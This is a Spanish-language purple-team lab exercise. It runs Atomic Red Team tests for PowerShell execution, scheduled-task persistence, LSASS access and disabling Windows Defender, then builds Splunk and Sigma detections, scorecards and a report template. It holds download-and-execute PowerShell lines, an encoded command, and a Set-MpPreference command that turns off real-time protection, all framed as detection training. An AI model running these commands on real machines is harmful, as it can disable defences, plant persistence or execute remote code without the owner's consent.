---
created: 2025-01-01
type: lab
level: 3
lab-number: 36
estimated-time: 120min
status: not-started
tags:
  - lab
  - purple-team
  - red-team
  - blue-team
---

# Lab 036: Purple Team Exercise

## Objetivo

Ejecutar ejercicio purple team para mejorar deteccion atacando y defendiendo simultaneamente.

---

## Prerequisitos

- Lab environment aislado
- Herramientas de ataque (Atomic Red Team)
- SIEM con logs activos
- Conocimiento de MITRE ATT&CK

---

## Parte 1: Introduccion a Purple Team

### Concepto

```
RED TEAM: Simula atacante
- Ejecuta tecnicas de ataque
- Documenta pasos
- Identifica gaps

BLUE TEAM: Defensa
- Detecta actividad
- Responde a incidentes
- Mejora controles

PURPLE TEAM: Colaboracion
- Red ejecuta tecnica
- Blue intenta detectar
- Juntos mejoran deteccion
- Documentan gaps y soluciones
```

### Framework del ejercicio

```
Para cada tecnica:
1. RED: Ejecutar tecnica
2. BLUE: Intentar detectar
3. ANALYZE: Revisar juntos
4. IMPROVE: Crear/mejorar deteccion
5. VALIDATE: Re-ejecutar y verificar
```

---

## Parte 2: Setup con Atomic Red Team

### Instalacion

```powershell
# Instalar Atomic Red Team
IEX (IWR 'https://raw.githubusercontent.com/redcanaryco/invoke-atomicredteam/master/install-atomicredteam.ps1' -UseBasicParsing)

# Importar modulo
Import-Module "C:\AtomicRedTeam\invoke-atomicredteam\Invoke-AtomicRedTeam.psd1"

# Listar tests disponibles
Invoke-AtomicTest T1059.001 -ShowDetails
```

### Estructura de test

```yaml
attack_technique: T1059.001
display_name: PowerShell
atomic_tests:
- name: Mimikatz
  description: Execute Mimikatz
  supported_platforms:
  - windows
  executor:
    command: |
      powershell.exe "IEX (New-Object Net.WebClient).DownloadString('https://...')"
    name: powershell
```

---

## Parte 3: Ejercicio 1 - Execution (T1059.001)

### RED: Ejecutar PowerShell malicioso

```powershell
# Test 1: PowerShell Encoded Command
Invoke-AtomicTest T1059.001 -TestNumbers 1

# Comando ejecutado:
powershell.exe -enc SQBFAFgAIAAoAE4AZQB3...

# Test 2: PowerShell Download Cradle
Invoke-AtomicTest T1059.001 -TestNumbers 2
```

### BLUE: Intentar detectar

```spl
# Splunk query para detectar
index=sysmon EventCode=1 Image="*powershell.exe"
| where match(CommandLine, "(?i)-enc|-encodedcommand")
| table _time, host, User, CommandLine

# O buscar patrones
index=sysmon EventCode=1 Image="*powershell.exe"
| regex CommandLine="(?i)(downloadstring|invoke-webrequest|iex|webclient)"
| table _time, host, User, CommandLine
```

### ANALYZE

```markdown
## Detection Analysis

### Technique: T1059.001 - PowerShell

| Test | Executed | Detected | Gap |
|------|----------|----------|-----|
| Encoded Command | Yes | No | Need PS logging |
| Download Cradle | Yes | Partial | Need better regex |

### Gaps Identified:
1. PowerShell Script Block Logging not enabled
2. No alerting rule for encoded commands
3. CommandLine truncated in some logs

### Improvements Needed:
1. Enable Script Block Logging (GPO)
2. Create Sigma rule for encoded commands
3. Increase command line capture length
```

### IMPROVE: Crear deteccion

```yaml
# Sigma rule
title: PowerShell Encoded Command Execution
id: abc123
status: experimental
description: Detects PowerShell with encoded commands
logsource:
    category: process_creation
    product: windows
detection:
    selection:
        Image|endswith: '\powershell.exe'
        CommandLine|contains:
            - '-enc'
            - '-encodedcommand'
            - '-e '
    condition: selection
level: high
```

### VALIDATE

```powershell
# Re-ejecutar test
Invoke-AtomicTest T1059.001 -TestNumbers 1

# Verificar deteccion
# [Buscar alerta en SIEM]
```

---

## Parte 4: Ejercicio 2 - Persistence (T1053.005)

### RED: Crear Scheduled Task

```powershell
# Ejecutar test
Invoke-AtomicTest T1053.005 -TestNumbers 1

# Comando ejecutado:
schtasks /create /tn "Test Task" /tr "cmd.exe /c calc.exe" /sc daily
```

### BLUE: Detectar

```spl
# Query
index=sysmon EventCode=1 Image="*schtasks.exe"
| where match(CommandLine, "(?i)/create")
| table _time, host, User, CommandLine

# O buscar Event ID 4698 (Task Created)
index=security EventCode=4698
| table _time, host, SubjectUserName, TaskName
```

### ANALYZE y IMPROVE

```markdown
## Scheduled Task Detection

### Current State:
- schtasks.exe execution logged: YES
- Event 4698 enabled: NO
- Alerting: NO

### Improvements:
1. Enable Task Scheduler audit logging
2. Create alert for suspicious task creation
3. Baseline legitimate scheduled tasks
```

---

## Parte 5: Ejercicio 3 - Credential Access (T1003.001)

### RED: LSASS Access

```powershell
# Ejecutar test
Invoke-AtomicTest T1003.001 -TestNumbers 1

# Simula acceso a LSASS (como Mimikatz)
```

### BLUE: Detectar

```spl
# Sysmon Event 10 - Process Access
index=sysmon EventCode=10 TargetImage="*lsass.exe"
| where NOT match(SourceImage, "(?i)(csrss|wininit|MsMpEng)")
| table _time, host, SourceImage, GrantedAccess

# Buscar GrantedAccess sospechosos
# 0x1010 = VM_READ + QUERY_LIMITED_INFO
# 0x1FFFFF = FULL_ACCESS
```

### ANALYZE

```markdown
## LSASS Access Detection

### Findings:
- Sysmon 10 capturing LSASS access: YES
- Baseline of legitimate access: NO
- Current false positive rate: HIGH

### Improvements:
1. Create whitelist of legitimate processes
2. Tune GrantedAccess thresholds
3. Correlate with other suspicious activity
```

---

## Parte 6: Ejercicio 4 - Defense Evasion (T1562.001)

### RED: Disable AV

```powershell
# Ejecutar test
Invoke-AtomicTest T1562.001 -TestNumbers 1

# Intenta deshabilitar Windows Defender
Set-MpPreference -DisableRealtimeMonitoring $true
```

### BLUE: Detectar

```spl
# Buscar cambios en Defender
index=sysmon EventCode=1
| where match(CommandLine, "(?i)Set-MpPreference.*Disable")
| table _time, host, User, CommandLine

# Buscar servicios detenidos
index=security EventCode=7036
| where match(Message, "(?i)(defender|antivirus|security).*stopped")
| table _time, host, Message
```

---

## Parte 7: Scoring y Metricas

### Detection Scorecard

```markdown
# Purple Team Exercise Scorecard

## Date: [fecha]
## Participants: [nombres]

## Results

| Technique | ID | Executed | Detected | Alert Fired | Score |
|-----------|-----|----------|----------|-------------|-------|
| PowerShell Execution | T1059.001 | ✓ | ✓ | ✗ | 1/3 |
| Scheduled Task | T1053.005 | ✓ | ✓ | ✓ | 3/3 |
| LSASS Access | T1003.001 | ✓ | ✗ | ✗ | 0/3 |
| Disable AV | T1562.001 | ✓ | ✓ | ✗ | 1/3 |

## Overall Score: 5/12 (42%)

## Priority Improvements:
1. LSASS access detection - CRITICAL
2. Alert creation for detected techniques
3. PowerShell Script Block Logging
```

### Metrics to Track

```
1. Detection Rate
   - Techniques executed: X
   - Techniques detected: Y
   - Rate: Y/X * 100%

2. Alert Rate
   - Detections with alerts: Z
   - Alert rate: Z/Y * 100%

3. Time to Detect
   - Average time from execution to detection
   - Goal: < 5 minutes for critical techniques

4. False Positive Rate
   - Alerts generated: A
   - True positives: B
   - FP Rate: (A-B)/A * 100%
```

---

## Parte 8: Reporte Final

### Template

```markdown
# Purple Team Exercise Report

## Executive Summary
Exercise conducted on [date] testing [X] techniques from MITRE ATT&CK.
Overall detection rate: [X]%

## Scope
- Techniques tested: [list]
- Systems in scope: [list]
- Tools used: Atomic Red Team, Splunk

## Results Summary

### Detection Coverage
| Category | Tested | Detected | Gap |
|----------|--------|----------|-----|
| Execution | 3 | 2 | 1 |
| Persistence | 2 | 1 | 1 |
| Credential Access | 2 | 0 | 2 |
| Defense Evasion | 2 | 1 | 1 |

### Critical Gaps
1. **LSASS Access (T1003.001)**
   - Current: No detection
   - Required: Sysmon Event 10 monitoring
   - Timeline: [date]

2. **PowerShell Script Block Logging**
   - Current: Disabled
   - Required: Enable via GPO
   - Timeline: [date]

## Detailed Findings

### Finding 1: LSASS Access Not Detected
- **Technique**: T1003.001
- **Severity**: Critical
- **Gap**: No Sysmon Event 10 monitoring
- **Recommendation**: Enable and alert on LSASS access
- **Detection Created**: [Yes/No]

### Finding 2: ...

## New Detections Created
1. Sigma Rule: PowerShell Encoded Command
2. Splunk Alert: Scheduled Task Creation
3. ...

## Recommendations
1. [Priority 1 recommendation]
2. [Priority 2 recommendation]

## Next Steps
1. Implement critical detections
2. Schedule follow-up exercise
3. Expand technique coverage

## Appendix
### A. Test Commands Executed
### B. Detection Queries Created
### C. MITRE ATT&CK Navigator Layer
```

---

## Ejercicio Final: Complete Purple Team

### Scenario

Ejecutar ejercicio purple team completo con:

```
Tecnicas a probar:
1. T1566.001 - Spearphishing Attachment (simulated)
2. T1059.001 - PowerShell
3. T1053.005 - Scheduled Task
4. T1003.001 - LSASS Memory
5. T1071.001 - Web Protocols (C2)
6. T1105 - Ingress Tool Transfer
```

### Entregables

1. Ejecutar cada tecnica
2. Documentar deteccion/gap
3. Crear detecciones faltantes
4. Validar nuevas detecciones
5. Reporte completo
6. MITRE Navigator layer actualizado

---

## Verificacion

Responde:
1. Que es purple teaming?
2. Como mides exito de deteccion?
3. Por que documentar gaps es importante?
4. Que es Atomic Red Team?

---

## Recursos

```
Herramientas:
- Atomic Red Team
- MITRE Caldera
- Infection Monkey
- Mordor datasets

Frameworks:
- MITRE ATT&CK
- Sigma Rules
- Detection Engineering

Practice:
- DetectionLab
- Purple Team Exercise Framework (PTEF)
```
